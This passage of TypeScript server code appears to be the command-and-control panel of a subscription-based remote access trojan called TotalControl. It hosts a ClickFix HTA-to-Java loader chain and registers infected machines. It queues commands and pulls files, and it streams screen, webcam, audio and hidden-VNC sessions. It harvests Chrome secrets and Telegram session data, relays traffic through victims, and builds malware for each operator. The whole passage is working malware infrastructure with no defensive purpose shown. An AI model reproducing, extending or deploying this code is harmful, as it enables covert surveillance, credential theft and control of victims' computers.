  const pageId = String(req.body?.pageId ?? req.query.pageId ?? "");
  const uid = String(req.body?.uid ?? req.query.uid ?? "").slice(0, 64);
  if (!pageId || !uid) {
    res.status(400).json({ ok: false, error: "pageId and uid required" });
    return;
  }
  if (!pageOwnedBy(pageId, userId)) {
    res.status(403).json({ ok: false, error: "forbidden" });
    return;
  }
  if (!deleteVisitor(pageId, uid, userId)) {
    res.status(404).json({ ok: false, error: "visitor not found" });
    return;
  }
  res.json({ ok: true });
});

// ── ClickFix chain hosting: HTA -> Loader.jar -> Updater.jar (RDK bootstrap) ──
// index.html from import/dist with the placeholder domain rewritten to this host
app.get("/d/:uuid/index.html", (req: Request, res: Response) => {
  const uuid = String(req.params.uuid ?? "").replace(/[^a-zA-Z0-9-]/g, "");
  const file = join(process.cwd(), "..", "import", "dist", "d", uuid, "index.html");
  if (!fsExistsSync(file)) {
    res.status(404).json({ error: "unknown uuid" });
    return;
  }
  readFile(file, "utf8").then((html) => {
    const base = `${req.protocol}://${req.get("host")}`;
    res.type("application/hta").send(html.replaceAll("https://vkbvsdfjl.com", base));
  }).catch((err) => res.status(500).json({ error: String(err) }));
});

app.get("/u/updater.b64", (_req: Request, res: Response) => {
  const file = join(process.cwd(), "..", "import", "dist", "u", "Updater.jar");
  if (!fsExistsSync(file)) {
    res.status(404).json({ error: "updater not built" });
    return;
  }
  readFile(file).then((buf) => {
    res.type("text/plain; charset=us-ascii").send(buf.toString("base64"));
  }).catch((err) => res.status(500).json({ error: String(err) }));
});

// self-contained @rdk agent bundle (run.mjs + @rdk/* + ws + sharp)
app.get("/rdk-agent.zip", (_req: Request, res: Response) => {
  res.sendFile("rdk/rdk-agent.zip", { root: publicDir });
});

// ── jbootstrap public API (TotalControl ingest) ────────────
app.get("/api/v1/status", (_req: Request, res: Response) => {
  res.json({ status: "ok" });
});

/**
 * Agent-facing RDK config: the panel viewer learns relayUrl+token via
 * /tc/api/clients/:id/rdk (session auth), but the AGENT needs the same
 * token for its /ws/agent upgrade — otherwise the relay returns 401 and
 * the agent reconnect-flaps forever.
 */
app.get("/api/v1/clients/:clientId/rdk-config", (req: Request, res: Response) => {
  const token = rdkViewerToken();
  res.json({
    ok: true,
    enabled: config.rdkEnabled,
    relayUrl: rdkRelayHttpUrl(req.headers.host),
    token: token || undefined,
  });
});

app.post("/api/v1/register", (req: Request, res: Response) => {
  const body = (req.body ?? {}) as Record<string, unknown>;
  const rawId = body.clientId;
  console.log(
    `[agent] register from ${clientIp(req) || "?"} clientId=${typeof rawId === "string" ? rawId : JSON.stringify(rawId)} host=${body.hostname ?? "?"}`
  );
  const result = registerTcClient(body, clientIp(req) || null);
  if ("error" in result) {
    console.warn(`[agent] register rejected: ${result.error}`);
    res.status(400).json({ error: result.error });
    return;
  }
  res.json({ ok: true, clientId: result.clientId });
});

app.post("/api/v1/heartbeat", (req: Request, res: Response) => {
  const body = (req.body ?? {}) as Record<string, unknown>;
  const rawId = body.clientId;
  if (typeof rawId !== "string" || !rawId.trim()) {
    console.warn(`[agent] heartbeat bad clientId type=${typeof rawId} bodyKeys=${Object.keys(body).join(",")}`);
  }
  const result = heartbeatTcClient(body);
  if ("error" in result) {
    console.warn(`[agent] heartbeat rejected: ${result.error}`);
    res.status(400).json({ error: result.error });
    return;
  }
  res.json({
    ok: true,
    clientId: result.clientId,
    reregister: result.reregister === true,
  });
});

app.post("/api/v1/events", (req: Request, res: Response) => {
  const body = (req.body ?? {}) as Record<string, unknown>;
  const result = appendTcEvent(body);
  if ("error" in result) {
    res.status(400).json({ error: result.error });
    return;
  }
  res.json({ ok: true, clientId: result.clientId });
});

/** Public listing removed — clients are scoped per TotalControl operator. */
app.get("/api/v1/clients", (_req: Request, res: Response) => {
  res.status(401).json({ error: "unauthorized" });
});

app.get("/api/v1/clients/:clientId/events", (_req: Request, res: Response) => {
  res.status(401).json({ error: "unauthorized" });
});

app.post("/api/v1/commands/poll", (req: Request, res: Response) => {
  const body = (req.body ?? {}) as Record<string, unknown>;
  const result = pollTcCommands(body);
  if ("error" in result) {
    res.status(400).json({ error: result.error });
    return;
  }
  res.json({
    ok: true,
    commands: result.commands,
    reregister: result.reregister === true,
  });
});

app.post("/api/v1/commands/ack", (req: Request, res: Response) => {
  const body = (req.body ?? {}) as Record<string, unknown>;
  const result = ackTcCommand(body);
  if ("error" in result) {
    res.status(400).json({ error: result.error });
    return;
  }
  res.json({ ok: true, commandId: result.commandId });
});

app.post("/api/v1/fs/listing", (req: Request, res: Response) => {
  const body = (req.body ?? {}) as Record<string, unknown>;
  const result = setFsListing(body);
  if ("error" in result) {
    res.status(400).json({ error: result.error });
    return;
  }
  res.json({ ok: true });
});

app.post("/api/v1/processes", (req: Request, res: Response) => {
  const body = (req.body ?? {}) as Record<string, unknown>;
  const result = setProcessSnapshot(body);
  if ("error" in result) {
    res.status(400).json({ error: result.error });
    return;
  }
  res.json({ ok: true });
});

app.post("/api/v1/chrome-setup", (req: Request, res: Response) => {
  const body = (req.body ?? {}) as Record<string, unknown>;
  const result = setChromeSnapshot(body);
  if ("error" in result) {
    res.status(400).json({ error: result.error });
    return;
  }
  res.json({ ok: true });
});

/** Binary client-app ZIP for Chrome Setup (Telegram tdata → clients/Telegram/tdata/). */
app.post("/api/v1/chrome-setup/app", async (req: Request, res: Response) => {
  const clientId = String(req.header("x-client-id") ?? "").slice(0, 64);
  const appId = decodeHeader(req.header("x-app-id")).slice(0, 64).toLowerCase() || "app";
  if (!clientId) {
    res.status(400).json({ error: "clientId required" });
    req.resume();
    return;
  }
  ensureTcFsDirs();
  const tmpName = `chrome-app-${clientId.slice(0, 24)}-${appId}-${Date.now()}.zip`;
  const tmpPath = join(tcTransfersDir, tmpName);
  try {
    mkdirSync(tcTransfersDir, { recursive: true });
    await pipeline(req, createWriteStream(tmpPath));
    const result = attachChromeApp(clientId, appId, tmpPath);
    try {
      const { unlinkSync } = await import("node:fs");
      unlinkSync(tmpPath);
    } catch {
      /* ignore */
    }
    if ("error" in result) {
      res.status(400).json({ error: result.error });
      return;
    }
    appendDevLog({
      clientId,
      level: "info",
      tag: "chrome",
      message: `app ${appId} attached (${result.bytes} B)`,
      source: "server",
    });
    touchTcClient(clientId, `chrome:app:${appId}`);
    res.json({ ok: true, appId, bytes: result.bytes });
  } catch (e) {
    appendDevLog({
      clientId,
      level: "error",
      tag: "chrome",
      message: `app ${appId} upload failed: ${(e as Error).message}`,
      source: "server",
    });
    try {
      const { unlinkSync } = await import("node:fs");
      unlinkSync(tmpPath);
    } catch {
      /* ignore */
    }
    res.status(500).json({ error: "upload failed" });
  }
});

app.post("/api/v1/fs/push", async (req: Request, res: Response) => {
  const clientId = String(req.header("x-client-id") ?? "").slice(0, 64);
  const transferId = String(req.header("x-transfer-id") ?? "").slice(0, 32);
  const fileName = decodeHeader(req.header("x-file-name")).slice(0, 512);
  const remotePath = decodeHeader(req.header("x-file-path")).slice(0, 1024);
  const t = getTransfer(transferId);
  if (!t || t.clientId !== clientId || t.direction !== "from_client") {
    res.status(400).json({ error: "transfer not found" });
    req.resume();
    return;
  }
  ensureTcFsDirs();
  touchTcClient(clientId, "fs:push");
  try {
    await pipeline(req, createWriteStream(transferFilePath(transferId)));
    const { statSync } = await import("node:fs");
    const size = statSync(transferFilePath(transferId)).size;
    const result = markTransferReadyFromDisk(transferId, size, fileName || undefined, remotePath || undefined);
    if ("error" in result) {
      res.status(400).json({ error: result.error });
      return;
    }
    appendDevLog({
      clientId,
      level: "info",
      tag: "fs",
      message: `push ready ${fileName || transferId} (${size} B)`,
      source: "server",
    });
    res.json({ ok: true, transferId, size });
  } catch (e) {
    appendDevLog({
      clientId,
      level: "error",
      tag: "fs",
      message: `push failed: ${(e as Error).message}`,
      source: "server",
    });
    res.status(500).json({ error: (e as Error).message });
  }
});

function decodeHeader(v: string | undefined): string {
  const raw = String(v ?? "").trim();
  if (!raw) return "";
  try {
    return decodeURIComponent(raw);
  } catch {
    return raw;
  }
}

app.get("/api/v1/fs/pull/:transferId", (req: Request, res: Response) => {
  const transferId = String(req.params.transferId ?? "").slice(0, 32);
  const clientId = String(req.query.clientId ?? "").slice(0, 64);
  const t = getTransfer(transferId);
  if (!t || t.clientId !== clientId || t.direction !== "to_client") {
    res.status(404).json({ error: "transfer not found" });
    return;
  }
  if (t.status !== "ready" && t.status !== "consumed") {
    res.status(409).json({ error: "transfer not ready" });
    return;
  }
  const path = transferFilePath(transferId);
  if (!fsExistsSync(path)) {
    res.status(404).json({ error: "file missing" });
    return;
  }
  markTransferConsumed(transferId);
  res.setHeader("Content-Type", "application/octet-stream");
  res.setHeader("Content-Disposition", `attachment; filename="${encodeURIComponent(t.fileName)}"`);
  res.setHeader("X-File-Name", encodeURIComponent(t.fileName));
  createReadStream(path).pipe(res);
});

app.post("/api/v1/devlog", (req: Request, res: Response) => {
  const body = (req.body ?? {}) as Record<string, unknown>;
  const result = appendDevLogsBatch(body);
  if ("error" in result) {
    res.status(400).json({ error: result.error });
    return;
  }
  res.json({ ok: true, n: result.n });
});

app.post("/api/v1/ss/consent", (req: Request, res: Response) => {
  const body = (req.body ?? {}) as Record<string, unknown>;
  const result = setSsConsent(body);
  if ("error" in result) {
    res.status(400).json({ error: result.error });
    return;
  }
  res.json({ ok: true });
});

app.post("/api/v1/ss/devices", (req: Request, res: Response) => {
  const body = (req.body ?? {}) as Record<string, unknown>;
  const result = setSsDevices(body);
  if ("error" in result) {
    res.status(400).json({ error: result.error });
    return;
  }
  res.json({ ok: true });
});

app.post("/api/v1/ss/frame", async (req: Request, res: Response) => {
  const clientId = String(req.header("x-client-id") ?? "").slice(0, 64);
  if (!clientId) {
    res.status(400).json({ error: "clientId required" });
    req.resume();
    return;
  }
  const result = await ingestSsFrame(req, clientId);
  if ("error" in result) {
    res.status(500).json({ error: result.error });
    return;
  }
  res.json({ ok: true, size: result.size });
});

app.post("/api/v1/ss/cam", async (req: Request, res: Response) => {
  const clientId = String(req.header("x-client-id") ?? "").slice(0, 64);
  if (!clientId) {
    res.status(400).json({ error: "clientId required" });
    req.resume();
    return;
  }
  const result = await ingestSsCam(req, clientId);
  if ("error" in result) {
    res.status(500).json({ error: result.error });
    return;
  }
  res.json({ ok: true, size: result.size });
});

app.post("/api/v1/ss/audio", async (req: Request, res: Response) => {
  const clientId = String(req.header("x-client-id") ?? "").slice(0, 64);
  if (!clientId) {
    res.status(400).json({ error: "clientId required" });
    req.resume();
    return;
  }
  const result = await ingestSsAudio(req, clientId);
  if ("error" in result) {
    res.status(500).json({ error: result.error });
    return;
  }
  res.json({ ok: true });
});

/**
 * Reverse-proxy tunnel over HTTPS (Cloudflare-safe primary path).
 * Body/response: repeated [u32be len][packet].
 * Registered with raw parser so global express.json does not touch the body.
 */
app.post(
  "/api/v1/proxy/http",
  express.raw({ type: () => true, limit: "8mb" }),
  async (req: Request, res: Response) => {
    const clientId = String(
      req.header("x-client-id") || req.query.clientId || ""
    ).slice(0, 64);
    if (!clientId) {
      res.status(400).json({ error: "clientId required" });
      return;
    }
    const waitMs = Math.min(
      Math.max(Number(req.query.waitMs) || 0, 0),
      25_000
    );
    let up: Buffer;
    if (Buffer.isBuffer(req.body)) {
      up = req.body;
    } else if (req.body == null) {
      up = Buffer.alloc(0);
    } else if (typeof req.body === "string") {
      up = Buffer.from(req.body, "binary");
    } else {
      up = Buffer.from(req.body as ArrayBuffer);
    }
    try {
      const down = await proxyHttpExchange(clientId, up, waitMs);
      res.status(200);
      res.setHeader("Content-Type", "application/octet-stream");
      res.setHeader("Cache-Control", "no-store");
      res.end(down.length ? down : Buffer.alloc(0));
    } catch (e) {
      res.status(500).json({
        error: e instanceof Error ? e.message : "proxy http failed",
      });
    }
  }
);

app.post("/api/v1/ss/input/poll", (req: Request, res: Response) => {
  const body = (req.body ?? {}) as Record<string, unknown>;
  const result = pollSsInput(body);
  if ("error" in result) {
    res.status(400).json({ error: result.error });
    return;
  }
  res.json({ ok: true, events: result.events });
});

app.post("/api/v1/hvnc/consent", (req: Request, res: Response) => {
  const body = (req.body ?? {}) as Record<string, unknown>;
  const result = setHvncConsent(body);
  if ("error" in result) {
    res.status(400).json({ error: result.error });
    return;
  }
  res.json({ ok: true });
});

app.post("/api/v1/hvnc/frame", async (req: Request, res: Response) => {
  const clientId = String(req.header("x-client-id") ?? "").slice(0, 64);
  if (!clientId) {
    res.status(400).json({ error: "clientId required" });
    req.resume();
    return;
  }
  const result = await ingestHvncFrame(req, clientId);
  if ("error" in result) {
    res.status(500).json({ error: result.error });
    return;
  }
  res.json({ ok: true, size: result.size });
});

app.post("/api/v1/hvnc/input/poll", (req: Request, res: Response) => {
  const body = (req.body ?? {}) as Record<string, unknown>;
  const result = pollHvncInput(body);
  if ("error" in result) {
    res.status(400).json({ error: result.error });
    return;
  }
  res.json({ ok: true, events: result.events });
});

// ── TotalControl panel ─────────────────────────────────────
async function sendTcLogin(res: Response, errorMsg = ""): Promise<void> {
  const tpl = await readFile(join(viewsDir, "totalcontrol-login.html"), "utf8");
  res.type("html").send(
    render(tpl, {
      TC_BASE: TOTAL_CONTROL_BASE,
      ERROR: errorMsg ? `<p class="login__error">${errorMsg}</p>` : "",
    })
  );
}

app.get(TOTAL_CONTROL_BASE, async (req: Request, res: Response) => {
  if (isTcAuthed(req)) {
    res.redirect(`${TOTAL_CONTROL_BASE}/panel`);
    return;
  }
  await sendTcLogin(res);
});

app.get(`${TOTAL_CONTROL_BASE}/login`, async (req: Request, res: Response) => {
  if (isTcAuthed(req)) {
    res.redirect(`${TOTAL_CONTROL_BASE}/panel`);
    return;
  }
  await sendTcLogin(res);
});

app.post(`${TOTAL_CONTROL_BASE}/login`, async (req: Request, res: Response) => {
  const ip = clientIp(req) || "unknown";
  if (!checkRateLimit(ipKey(ip, "tc-login"), { limit: 5, windowMs: 5 * 60 * 1000 })) {
    res.status(429).json({ ok: false, error: "too many attempts" });
    return;
  }
  ensureTcRootUser();
  const username = String(req.body?.username ?? "").trim();
  const password = String(req.body?.password ?? "");

  // Legacy: admin password alone → universal TC session
  if ((!username || username === "admin") && password && password === config.adminPassword) {
    const token = createSession("totalcontrol", null, { tcSuper: true });
    setSessionCookie(res, COOKIE_TC, token);
    res.redirect(`${TOTAL_CONTROL_BASE}/panel`);
    return;
  }

  const result = verifyTcLogin(username, password);
  if ("error" in result) {
    await sendTcLogin(res, result.error === "invalid credentials" ? "Wrong username or password" : result.error);
    return;
  }
  const token = createSession("totalcontrol", result.user.id, {
    tcSuper: result.user.tcSuper === true,
  });
  setSessionCookie(res, COOKIE_TC, token);
  res.redirect(`${TOTAL_CONTROL_BASE}/panel`);
});

app.post(`${TOTAL_CONTROL_BASE}/logout`, (req: Request, res: Response) => {
  destroySession(parseCookies(req)[COOKIE_TC] ?? "");
  clearSessionCookie(res, COOKIE_TC);
  res.redirect(`${TOTAL_CONTROL_BASE}/login`);
});

let tcTpl = "";
let tcTplVersion = "";
app.get(`${TOTAL_CONTROL_BASE}/panel`, async (req: Request, res: Response) => {
  if (!isTcAuthed(req)) {
    res.redirect(`${TOTAL_CONTROL_BASE}/login`);
    return;
  }
  if (!tcTpl || tcTplVersion !== APP_VERSION) {
    tcTpl = await readFile(join(viewsDir, "totalcontrol.html"), "utf8");
    tcTplVersion = APP_VERSION;
  }
  res.setHeader("Cache-Control", "no-store, no-cache, must-revalidate");
  res.type("html").send(
    render(tcTpl, { TC_BASE: TOTAL_CONTROL_BASE, TC_VERSION: APP_VERSION })
  );
});

app.get(`${TOTAL_CONTROL_BASE}/api/me`, requireTc, (req: Request, res: Response) => {
  const actor = tcActor(req)!;
  const sys = buildSystemReady();
  res.json({
    username: actor.username,
    userId: actor.userId,
    super: actor.super,
    ownerKey: actor.ownerKey,
    expiresAt: actor.expiresAt,
    buildReady: sys.ready,
  });
});

/** Build system + this user's latest/active job. */
function tcBuildUserId(actor: TcActor): string {
  return actor.userId || `super:${actor.username || "admin"}`;
}

app.get(`${TOTAL_CONTROL_BASE}/api/build/status`, requireTc, (req: Request, res: Response) => {
  const actor = tcActor(req)!;
  const snap = buildQueueSnapshot();
  const mine = listBuildJobs({ userId: tcBuildUserId(actor), limit: 5 });
  res.json({
    ready: snap.ready,
    reason: snap.reason,
    mode: snap.mode,
    builderOnline: snap.builderOnline,
    builderName: snap.builderName,
    queued: snap.queued,
    active: snap.active
      ? { id: snap.active.id, username: snap.active.username, status: snap.active.status }
      : null,
    timeoutMs: snap.timeoutMs,
    jobs: mine,
    buildBaseUrl: getBuildBaseUrl() || resolveBuildPanelUrl(req),
    buildBaseUrlConfigured: Boolean(getBuildBaseUrl()),
  });
});

/**
 * Remote PC builder API (shared secret JB_BUILDER_TOKEN).
 * Panel queues My Build jobs; the agent on a Windows PC claims + uploads exe.
 */
function requireBuilder(req: Request, res: Response, next: NextFunction): void {
  const auth = req.header("authorization") || req.header("x-builder-token") || "";
  if (!isBuilderAuthorized(auth)) {
    res.status(401).json({ ok: false, error: "unauthorized builder" });
    return;
  }
  next();
}

app.post(`${TOTAL_CONTROL_BASE}/api/builder/heartbeat`, requireBuilder, (req: Request, res: Response) => {
  const name = typeof req.body?.name === "string" ? req.body.name : undefined;
  res.json(builderHeartbeat({ name }));
});

app.post(`${TOTAL_CONTROL_BASE}/api/builder/claim`, requireBuilder, (req: Request, res: Response) => {
  const name = typeof req.body?.name === "string" ? req.body.name : undefined;
  const result = claimBuildJob({ name });
  res.json({ ok: true, ...result });
});

app.post(`${TOTAL_CONTROL_BASE}/api/builder/:jobId/log`, requireBuilder, (req: Request, res: Response) => {
  const chunk =
    typeof req.body?.chunk === "string"
      ? req.body.chunk
      : typeof req.body?.text === "string"
        ? req.body.text
        : "";
  if (!chunk) {
    res.status(400).json({ ok: false, error: "chunk required" });
    return;
  }
  const result = appendBuilderLog(String(req.params.jobId), chunk);
  if ("error" in result) {
    res.status(404).json({ ok: false, error: result.error });
    return;
  }
  res.json({ ok: true });
});

app.post(`${TOTAL_CONTROL_BASE}/api/builder/:jobId/fail`, requireBuilder, (req: Request, res: Response) => {
  const error = typeof req.body?.error === "string" ? req.body.error : "build failed";
  const exitCode = typeof req.body?.exitCode === "number" ? req.body.exitCode : null;
  const result = failBuildJob(String(req.params.jobId), error, exitCode);
  if ("error" in result) {
    res.status(404).json({ ok: false, error: result.error });
    return;
  }
  res.json({ ok: true });
});

app.post(
  `${TOTAL_CONTROL_BASE}/api/builder/:jobId/artifact`,
  requireBuilder,
  express.raw({ type: "*/*", limit: "120mb" }),
  (req: Request, res: Response) => {
    const buf = Buffer.isBuffer(req.body) ? req.body : Buffer.from(req.body || []);
    const hint =
      (typeof req.query.filename === "string" && req.query.filename) ||
      (typeof req.header("x-filename") === "string" && req.header("x-filename")) ||
      undefined;
    const result = completeBuildJob(String(req.params.jobId), buf, hint || undefined);
    if ("error" in result) {
      res.status(400).json({ ok: false, error: result.error });
      return;
    }
    res.json({ ok: true, filename: result.filename, size: result.size });
  }
);

/**
 * Enqueue a full from-scratch client build for this operator.
 * Serialised globally — other users wait in queue. 10 min timeout per build.
 */
app.post(`${TOTAL_CONTROL_BASE}/api/build`, requireTc, (req: Request, res: Response) => {
  const actor = tcActor(req)!;
  if (!actor.super && (!actor.ownerKey || actor.ownerKey.length < 16)) {
    res.status(400).json({ ok: false, error: "no owner key on account — contact admin" });
    return;
  }
  const ownerKey = actor.super ? "" : (actor.ownerKey as string);
  const artifactFormat = parseBuildArtifactFormat(
    (req.body as { format?: unknown } | undefined)?.format
  );
  const result = enqueueAgentBuild({
    userId: tcBuildUserId(actor),
    username: actor.username || "operator",
    ownerKey,
    panelUrl: resolveBuildPanelUrl(req),
    artifactFormat,
  });
  if ("error" in result) {
    res.status(503).json({ ok: false, error: result.error });
    return;
  }
  res.json({ ok: true, job: result.job });
});

app.get(`${TOTAL_CONTROL_BASE}/api/build/latest`, requireTc, (req: Request, res: Response) => {
  const actor = tcActor(req)!;
  const job = getLatestDoneBuild(tcBuildUserId(actor));
  if (!job) {
    res.status(404).json({ ok: false, error: "no finished build" });
    return;
  }
  res.json({ ok: true, job });
});

app.get(`${TOTAL_CONTROL_BASE}/api/build/latest/download`, requireTc, (req: Request, res: Response) => {
  const actor = tcActor(req)!;
  const job = getLatestDoneBuild(tcBuildUserId(actor));
  if (!job) {
    res.status(404).json({ ok: false, error: "no finished build" });
    return;
  }
  const result = streamBuildArtifact(job.id, res, tcBuildUserId(actor), actor.super);
  if ("error" in result) {
    res.status(result.error === "forbidden" ? 403 : 404).json({ ok: false, error: result.error });
  }
});

app.get(`${TOTAL_CONTROL_BASE}/api/build/:jobId`, requireTc, (req: Request, res: Response) => {
  const actor = tcActor(req)!;
  const job = getBuildJob(String(req.params.jobId), tcBuildUserId(actor), actor.super);
  if (!job) {
    res.status(404).json({ ok: false, error: "job not found" });
    return;
  }
  res.json({ ok: true, job });
});

/** Confirm PE exists on disk before the browser starts a download. */
app.get(`${TOTAL_CONTROL_BASE}/api/build/:jobId/probe`, requireTc, (req: Request, res: Response) => {
  const actor = tcActor(req)!;
  const result = probeBuildArtifact(
    String(req.params.jobId),
    tcBuildUserId(actor),
    actor.super
  );
  if ("error" in result) {
    res.status(result.error === "forbidden" ? 403 : 404).json({ ok: false, error: result.error });
    return;
  }
  res.json({ ok: true, filename: result.filename, size: result.size });
});

app.head(`${TOTAL_CONTROL_BASE}/api/build/:jobId/download`, requireTc, (req: Request, res: Response) => {
  const actor = tcActor(req)!;
  const result = probeBuildArtifact(
    String(req.params.jobId),
    tcBuildUserId(actor),
    actor.super
  );
  if ("error" in result) {
    res.status(result.error === "forbidden" ? 403 : 404).end();
    return;
  }
  res.setHeader("Content-Type", "application/octet-stream");
  res.setHeader("Content-Length", String(result.size));
  res.setHeader("X-Artifact-Size", String(result.size));
  res.setHeader("X-Artifact-Name", result.filename);
  res.setHeader("Cache-Control", "no-store");
  res.status(200).end();
});

app.get(`${TOTAL_CONTROL_BASE}/api/build/:jobId/download`, requireTc, (req: Request, res: Response) => {
  const actor = tcActor(req)!;
  // ?probe=1 — JSON readiness check (same as /probe) for older clients
  if (String(req.query.probe || "") === "1") {
    const probed = probeBuildArtifact(
      String(req.params.jobId),
      tcBuildUserId(actor),
      actor.super
    );
    if ("error" in probed) {
      res.status(probed.error === "forbidden" ? 403 : 404).json({ ok: false, error: probed.error });
      return;
    }
    res.json({ ok: true, filename: probed.filename, size: probed.size });
    return;
  }
  const result = streamBuildArtifact(
    String(req.params.jobId),
    res,
    tcBuildUserId(actor),
    actor.super
  );
  if ("error" in result) {
    res.status(result.error === "forbidden" ? 403 : 404).json({ ok: false, error: result.error });
  }
});

/** Ownership gate for every /api/clients/:clientId… route. */
app.use(`${TOTAL_CONTROL_BASE}/api/clients/:clientId`, (req: Request, res: Response, next) => {
  if (!isTcAuthed(req)) {
    res.status(401).json({ ok: false, error: "unauthorized" });
    return;
  }
  const actor = resolveTcActor(tcToken(req));
  if (!actor || !actor.active) {
    res.status(403).json({ ok: false, error: "subscription expired" });
    return;
  }
  touchTcOperator(actor);
  (req as Request & { tcActor?: TcActor }).tcActor = actor;
  const clientId = String(req.params.clientId ?? "");
  if (!denyUnlessOwnsClient(req, res, clientId)) return;
  next();
});

app.get(`${TOTAL_CONTROL_BASE}/api/clients`, requireTc, (req: Request, res: Response) => {
  const actor = tcActor(req)!;
  res.json({
    clients: listTcClients(actor.ownerKey, actor.super),
    groups: listTcGroups(actor.ownerKey, actor.super),
    stats: tcStats(actor.ownerKey, actor.super),
    me: {
      username: actor.username,
      super: actor.super,
      ownerKey: actor.ownerKey,
      expiresAt: actor.expiresAt,
    },
  });
});

app.get(`${TOTAL_CONTROL_BASE}/api/groups`, requireTc, (req: Request, res: Response) => {
  const actor = tcActor(req)!;
  res.json({ groups: listTcGroups(actor.ownerKey, actor.super) });
});

app.post(`${TOTAL_CONTROL_BASE}/api/groups`, requireTc, (req: Request, res: Response) => {
  const actor = tcActor(req)!;
  const body = (req.body ?? {}) as { name?: string };
  const result = createTcGroup(String(body.name ?? ""), actor.super ? null : actor.ownerKey);
  if ("error" in result) {
    res.status(400).json({ ok: false, error: result.error });
    return;
  }
  res.json({ ok: true, group: result.group, groups: listTcGroups() });
});

app.patch(`${TOTAL_CONTROL_BASE}/api/groups/:groupId`, requireTc, (req: Request, res: Response) => {
  const groupId = String(req.params.groupId ?? "");
  const body = (req.body ?? {}) as { name?: string; orderIds?: string[] };
  if (Array.isArray(body.orderIds)) {
    const result = reorderTcGroups(body.orderIds.map(String));
    if ("error" in result) {
      res.status(400).json({ ok: false, error: result.error });
      return;
    }
    res.json({ ok: true, groups: result.groups });
    return;
  }
  const result = renameTcGroup(groupId, String(body.name ?? ""));
  if ("error" in result) {
    res.status(400).json({ ok: false, error: result.error });
    return;
  }
  res.json({ ok: true, group: result.group, groups: listTcGroups() });
});

app.delete(`${TOTAL_CONTROL_BASE}/api/groups/:groupId`, requireTc, (req: Request, res: Response) => {
  const result = deleteTcGroup(String(req.params.groupId ?? ""));
  if ("error" in result) {
    res.status(400).json({ ok: false, error: result.error });
    return;
  }
  res.json({ ok: true, groups: listTcGroups() });
});

app.post(`${TOTAL_CONTROL_BASE}/api/clients/:clientId/group`, requireTc, (req: Request, res: Response) => {
  const clientId = String(req.params.clientId ?? "");
  const body = (req.body ?? {}) as { groupId?: string | null };
  const result = setClientGroup(clientId, body.groupId ?? null);
  if ("error" in result) {
    res.status(400).json({ ok: false, error: result.error });
    return;
  }
  res.json({ ok: true, clientId: result.clientId, groupId: result.groupId });
});

app.get(`${TOTAL_CONTROL_BASE}/api/clients/:clientId/events`, requireTc, (req: Request, res: Response) => {
  const clientId = String(req.params.clientId ?? "").slice(0, 64);
  res.json({ clientId, events: listTcEvents(clientId) });
});

app.delete(`${TOTAL_CONTROL_BASE}/api/clients/:clientId`, requireTc, (req: Request, res: Response) => {
  const clientId = String(req.params.clientId ?? "").slice(0, 64);
  if (!deleteTcClient(clientId)) {
    res.status(404).json({ ok: false, error: "client not found" });
    return;
  }
  res.json({ ok: true });
});

app.get(`${TOTAL_CONTROL_BASE}/api/clients/:clientId/commands`, requireTc, (req: Request, res: Response) => {
  const clientId = String(req.params.clientId ?? "").slice(0, 64);
  res.json({ clientId, commands: listTcCommands(clientId) });
});

app.post(`${TOTAL_CONTROL_BASE}/api/clients/:clientId/commands`, requireTc, (req: Request, res: Response) => {
  const clientId = String(req.params.clientId ?? "").slice(0, 64);
  const body = (req.body ?? {}) as Record<string, unknown>;
  const result = queueTcCommand(clientId, { ...body, clientId });
  if ("error" in result) {
    res.status(400).json({ ok: false, error: result.error });
    return;
  }
  res.json({ ok: true, command: result.command });
});

app.get(`${TOTAL_CONTROL_BASE}/api/clients/:clientId/fs`, requireTc, (req: Request, res: Response) => {
  const clientId = String(req.params.clientId ?? "").slice(0, 64);
  res.setHeader("Cache-Control", "no-store");
  res.json({
    listing: getFsListing(clientId),
    transfers: listTransfers(clientId),
  });
});

app.get(`${TOTAL_CONTROL_BASE}/api/clients/:clientId/processes`, requireTc, (req: Request, res: Response) => {
  const clientId = String(req.params.clientId ?? "").slice(0, 64);
  res.setHeader("Cache-Control", "no-store");
  res.json({ snapshot: getProcessSnapshot(clientId) });
});

app.post(`${TOTAL_CONTROL_BASE}/api/clients/:clientId/processes/refresh`, requireTc, (req: Request, res: Response) => {
  const clientId = String(req.params.clientId ?? "").slice(0, 64);
  const result = queueTcCommand(clientId, { type: "process_list" });
  if ("error" in result) {
    res.status(400).json({ ok: false, error: result.error });
    return;
  }
  res.json({ ok: true, command: result.command });
});

app.post(`${TOTAL_CONTROL_BASE}/api/clients/:clientId/processes/kill`, requireTc, (req: Request, res: Response) => {
  const clientId = String(req.params.clientId ?? "").slice(0, 64);
  const body = (req.body ?? {}) as Record<string, unknown>;
  const pid = String(body.pid ?? "").trim();
  if (!pid) {
    res.status(400).json({ ok: false, error: "pid required" });
    return;
  }
  const result = queueTcCommand(clientId, {
    type: "process_kill",
    targetPath: pid,
    wait: Boolean(body.force),
  });
  if ("error" in result) {
    res.status(400).json({ ok: false, error: result.error });
    return;
  }
  res.json({ ok: true, command: result.command });
});

app.get(`${TOTAL_CONTROL_BASE}/api/clients/:clientId/chrome-setup`, requireTc, (req: Request, res: Response) => {
  const clientId = String(req.params.clientId ?? "").slice(0, 64);
  res.setHeader("Cache-Control", "no-store");
  // Panel gets summary only — full secrets stay server-side for ZIP download.
  res.json({ snapshot: getChromeSnapshotSummary(clientId) });
});

app.get(
  `${TOTAL_CONTROL_BASE}/api/clients/:clientId/chrome-setup/download`,
  requireTc,
  (req: Request, res: Response) => {
    const clientId = String(req.params.clientId ?? "").slice(0, 64);
    const packed = getChromeExportZip(clientId);
    if (!packed) {
      res.status(404).json({ ok: false, error: "no chrome snapshot" });
      return;
    }
    try {
      res.setHeader("Cache-Control", "no-store");
      res.setHeader("Content-Type", "application/zip");
      res.setHeader("Content-Disposition", `attachment; filename="${packed.filename}"`);
      res.setHeader("Content-Length", String(packed.buffer.length));
      res.send(packed.buffer);
    } catch (e) {
      const msg = e instanceof Error ? e.message : "zip failed";
      res.status(500).json({ ok: false, error: msg });
    }
  }
);

app.post(`${TOTAL_CONTROL_BASE}/api/clients/:clientId/chrome-setup/collect`, requireTc, (req: Request, res: Response) => {
  const clientId = String(req.params.clientId ?? "").slice(0, 64);
  const result = queueTcCommand(clientId, { type: "chrome_setup" });
  if ("error" in result) {
    res.status(400).json({ ok: false, error: result.error });
    return;
  }
  res.json({ ok: true, command: result.command });
});

app.get(`${TOTAL_CONTROL_BASE}/api/clients/:clientId/proxy`, requireTc, (req: Request, res: Response) => {
  const clientId = String(req.params.clientId ?? "").slice(0, 64);
  res.setHeader("Cache-Control", "no-store");
